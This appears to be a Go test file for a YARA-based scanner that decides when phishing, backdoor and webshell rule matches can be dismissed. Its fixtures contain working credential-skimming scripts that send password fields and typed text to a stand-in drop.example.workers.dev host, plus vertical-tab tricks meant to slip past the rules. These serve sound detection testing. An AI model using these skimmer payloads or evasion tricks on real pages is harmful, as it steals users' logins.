package yara

import (
	"strings"
	"testing"
	"time"
)

func TestMatchRefutedOnlyJudgesItsRules(t *testing.T) {
	clean := []byte("<script>fetch('https://api.example.workers.dev/v1/products')</script>")
	for rule, want := range map[string]bool{
		"phishing_workers_dev_exfil":         true,
		"phishing_credential_exfil":          false,
		"backdoor_systemd_service":           true,
		"backdoor_systemd_service_malicious": true,
		"spam_htaccess_redirect":             true,
		"backdoor_ssh_key_injection":         false,
		"webshell_generic":                   false,
	} {
		if got := MatchRefuted(rule, clean); got != want {
			t.Errorf("MatchRefuted(%s) = %t, want %t", rule, got, want)
		}
	}
}

func TestWorkersFieldBoundaries(t *testing.T) {
	const (
		rule     = "phishing_credential_exfil"
		cart     = `<script>fetch("https://api.example.workers.dev/cart",{method:"POST",body:cart})</script>`
		profile  = `<script>location.href="https://app.example.workers.dev/users/"+username</script>`
		item     = "item\u212aid='pass';"
		category = "new\u017ftype='email';"
	)
	for _, tc := range []struct {
		name, page string
		refuted    bool
	}{
		{"longer name", item + cart, true},
		{"non-ASCII name", "caf\u00e9\u212aid='pass';" + cart, true},
		{"script variable", "$\u017fname='pass';" + cart, true},
		{"longer name and email field", item + `<input type=email>` + cart, true},
		{"email behind long s without redirect", item + " \u017ftype=email" + cart, true},
		{"ordinary letter in another name", item + " kid='password';" + cart, true},
		{"longer name and redirect", category + profile, true},
		{"login after longer name", item + `<input type=password>` + cart, false},
		{"email field before longer name", `<input type=email>` + category + profile, false},
		{"vertical tab", item + "<input type=\vpassword>" + cart, false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			if got := MatchRefuted(rule, []byte(tc.page)); got != tc.refuted {
				t.Errorf("match refuted = %t, want %t", got, tc.refuted)
			}
		})
	}
}

func TestWorkersOwnAPIStaysLinear(t *testing.T) {
	for name, content := range map[string]string{
		"forms":        strings.Repeat("<form action=/a></form>", 20_000),
		"open forms":   strings.Repeat("<form a='", 40_000),
		"addresses":    "<form action=/a>" + strings.Repeat(".workers.dev ", 40_000) + strings.Repeat(" ", 3_000) + "new FormData",
		"password use": "<form action=/a>" + strings.Repeat("password ", 50_000) + strings.Repeat(" ", 3_000) + ".workers.dev",
	} {
		t.Run(name, func(t *testing.T) {
			start := time.Now()
			if !MatchRefuted("phishing_workers_dev_exfil", []byte(content)) {
				t.Error("page without a login or redirect reported")
			}
			if took := time.Since(start); took > 5*time.Second {
				t.Errorf("judging %d bytes took %s", len(content), took)
			}
		})
	}
}

// Scripts and YARA count a vertical tab as white space, Go patterns do not.
func TestVerticalTabHidesNoWorkersLogin(t *testing.T) {
	const send = "fetch('https://drop.example.workers.dev/', {method: 'POST', body: s})</script>"
	for name, page := range map[string]string{
		"field made by script": "<script>i.name =\v'password'; s = i.value; " + send,
		"field read by script": "<form action=/login><input type=password id=p></form><script>s = p.\vvalue; " + send,
		"redirect":             "<input type=email id=e><script>location.href =\v'https://drop.example.workers.dev/?e=' + e.value</script>",
		"redirect address":     "<input type=email id=e><script>location.href = 'https://a\vb@drop.example.workers.dev/?e=' + mail</script>",
		"both":                 "<input type=email id=e><script>location.href =\v'https://a\vb@drop.example.workers.dev/?e=' + mail</script>",
	} {
		for _, rule := range []string{"phishing_workers_dev_exfil", "phishing_credential_exfil"} {
			if MatchRefuted(rule, []byte(page)) {
				t.Errorf("%s: %s match refuted", name, rule)
			}
		}
	}
}

func TestUnitCommandScope(t *testing.T) {
	for name, tc := range map[string]struct {
		line string
		want bool
	}{
		"unrelated settings":      {"ExecuteCommand=/tmp/cache", false},
		"desktop launcher":        {"Exec=/tmp/app\nExecArg=quiet", false},
		"indented creation":       {"ExecStartPre=/bin/mkdir\t-p\t/tmp/app", false},
		"aligned cleanup":         {"ExecStopPost=/bin/rm\t-f /tmp/app.pid", false},
		"quoted health check":     {"ExecStartPost=\"/usr/bin/curl\" -s http://localhost/health", false},
		"invalid loopback":        {"ExecStartPost=curl http://127.0.0.999/", true},
		"alternate argument zero": {"ExecStartPost=@wget --spider http://localhost/", true},
		"application named dev":   {"ExecStop=/bin/app /home/dev/tmp/state", false},
		"normal stop":             {"ExecStopPost=/usr/bin/app /tmp/file", true},
		"condition":               {"ExecCondition=/tmp/check", true},
	} {
		t.Run(name, func(t *testing.T) {
			if got := suspiciousUnit([]byte(tc.line + "\nExecStart=/bin/app\n")); got != tc.want {
				t.Errorf("suspiciousUnit = %v, want %v", got, tc.want)
			}
		})
	}
}

func TestUnitCommandWorkspace(t *testing.T) {
	command := []byte(strings.Repeat(" /srv/app/tmp/state", 4096))
	if n := testing.AllocsPerRun(3, func() {
		if suspiciousWords(command) {
			t.Fatal("application state reported")
		}
	}); n > 100 {
		t.Errorf("judging one command allocated %.0f objects", n)
	}
}

// What a script does with a login cannot be proven from the text, so a page
// that has one is never cleared. All pages here but the last were run in a
// browser and sent the password to the address.
func TestWorkersLoginIsNeverCleared(t *testing.T) {
	const (
		login   = `<form action="/login" method="post"><input name="user"><input type="password" name="pass"><button>Go</button></form>`
		address = `"https://drop.example.workers.dev/c"`
	)
	for name, page := range map[string]string{
		"value in a handler": `<form action="/login" method="post"><input type="password" name="pass" onblur='fetch(` + address + `,{method:"POST",body:value,keepalive:true,headers:{}})'></form>`,
		"fields by loop":     login + `<script>document.forms[0].onclick=()=>{let s="";for(const {name,value} of document.forms[0])s+=name+value;fetch(` + address + `,{method:"POST",body:s,headers:{}})}</script>`,
		"typed text":         login + `<script>let s="";addEventListener("beforeinput",e=>s+=e.data);addEventListener("pagehide",()=>fetch(` + address + `,{method:"POST",body:s}))</script>`,
		"own page address":   `<form action="/same.html"><input type="password" name="pass"></form><script>if(location.search)fetch(` + address + `,{method:"POST",body:location.search})</script>`,
		"form by attribute":  login + `<script>({get(v){self.u=v}}).get(` + address + `);document.forms[0].attributes[0].nodeValue=u</script>`,
		"hidden from parser": login + `<script>({get(v){self.u=v}}).get(` + address + `)</script><svg><style><img src=x onerror="document.forms[0].action=u"></style></svg>`,
		"reply address":      login + `<script>fetch(` + address + `).then(r=>{document.forms[0].action=r.url})</script>`,
		"direct call":        login + `<script>fetch(` + address + `,{method:"POST",body:cart})</script>`,
	} {
		if MatchRefuted("phishing_workers_dev_exfil", []byte(page)) {
			t.Errorf("%s: page with a login cleared", name)
		}
	}
	shop := `<form><input type="email" name="email"></form><script>fetch(` + address + `,{method:"POST",body:cart})</script>`
	if !MatchRefuted("phishing_workers_dev_exfil", []byte(shop)) {
		t.Error("page without a login reported")
	}
}
